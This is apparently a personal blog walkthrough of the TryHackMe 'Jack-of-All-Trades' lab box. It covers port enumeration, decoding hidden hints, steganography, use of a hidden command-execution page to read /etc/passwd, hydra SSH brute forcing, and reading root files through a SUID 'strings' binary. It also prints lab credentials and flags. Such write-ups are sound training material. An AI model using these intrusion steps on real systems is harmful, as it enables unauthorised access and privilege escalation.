---
title: "TryHackMe Jack-of-All-Trades Walkthrough"
description: "TryHackMe Machine Walkthrough"
date: 2025-07-29 00:00:00 +0530
categories: [Walkthrough]
tags: [TryHackMe,Jack-of-All-Trades,Walkthrough,Linux]
image :
    path : /assets/img/jackofalltrades/banner.png
---

- Jack-of-All-Trades is a Linux Easy box on TryHackMe that lives up to its name , it throws a bit of everything at us : swapped ports , base64 and base32 encoding , steganography , a hidden command execution page , a cheeky little SSH brute force and finally a SUID `strings` for the root flag .

| Name       | Jack-of-All-Trades |
| ---------- | ------------------ |
| Level      | Easy               |
| Technology | Linux              |
| Platform   | Tryhackme          |

So let's start .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
---------
- the nmap scan immediately shows something unusual , the services are swapped , HTTP is running on port 22 and SSH is on port 80 .

```bash
nmap -sC -sV -p- --min-rate=4000 -oN result.txt 10.201.39.250
```

```
PORT   STATE SERVICE VERSION
22/tcp open  http    Apache httpd 2.4.10 ((Debian))
|_http-title: Jack-of-all-trades!
80/tcp open  ssh     OpenSSH 6.7p1 Debian 5 (protocol 2.0)
```

- browsers block port 22 by default , so to view the site i had to whitelist it in Firefox via `about:config` by adding `22` to `network.security.ports.banned.override` . then i curled the page and read the source carefully .

```bash
curl http://10.201.39.250:22/
```

- the HTML had two very useful comments , one pointing at a `/recovery.php` page and one base64 blob .

```html
<!--Note to self - If I ever get locked out I can get back in at /recovery.php! -->
```

![](/assets/img/jackofalltrades/20250901182200.png)

- decoding the base64 comment gave me a name and a password .

```bash
echo "UmVtZW1iZXIgdG8gd2lzaCBKb2hueSBHcmF2ZXM..." | base64 -d
Remember to wish Johny Graves well with his crypto jobhunting! His encoding systems are amazing! Also gotta remember your password: u?WtKSraq
```

- the `/recovery.php` page had its own hidden comment , this time a base32 blob , and the home page also pointed me at the `stego.jpg` dinosaur image .

![](/assets/img/jackofalltrades/20250901183117.png)

## <span style="color: DarkSalmon;"><b># Foothold</b></span>
---------
- the "amazing encoding systems" and the dinosaur picture were the hint for steganography . i used steghide against `stego.jpg` with the password from earlier and pulled out a hidden credentials file .

![](/assets/img/jackofalltrades/20250901183258.png)

```
cat cms.creds
Username: jackinthebox
Password: TplFxiSHjY

/nnxhweOV/index.php
```

- that pointed me at a hidden page `/nnxhweOV/index.php` which turned out to be a simple command execution endpoint through a `cmd` parameter .

```
http://10.201.39.250:22/nnxhweOV/index.php?cmd=cat%20/etc/passwd
```

![](/assets/img/jackofalltrades/20250901190441.png)

- reading `/etc/passwd` confirmed a user `jack` on the box .

```
root:x:0:0:root:/root:/bin/bash
jack:x:1000:1000:jack,,,:/home/jack:/bin/bash
```

- the recovery comment and the decoded hints all circled around jack , so i brute forced SSH ( on port 80 ) with hydra and landed valid creds for jack .

```
[80][ssh] host: 10.201.10.214   login: jack   password: ITMJpGGIqg1jn?>@
```

![](/assets/img/jackofalltrades/20250901191454.png)

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
---------
- in jack's home there was a `user.jpg` , and the user flag was hidden inside it with steganography again , which i extracted after transferring it over .

```
securi-tay2020_{p3ngu1n-hunt3r-3xtr40rd1n41r3}
```

- for root , jack was not in the sudoers file , so i checked for SUID binaries .

```bash
find / -type f -perm -4000 2>/dev/null
```

- and there it was , the classic mistake , `strings` with the SUID bit set . that means i can read any file on the system as root , including the root flag .

```bash
jack@jack-of-all-trades:~$ strings /root/root.txt
```

- the root flag was sitting right there at the bottom of jack's rather incriminating to do list .

- and that's Jack-of-All-Trades , a box that really earns its name by making you touch encoding , stego , hidden pages , RCE and a SUID misconfig all in one short run .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, I’d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
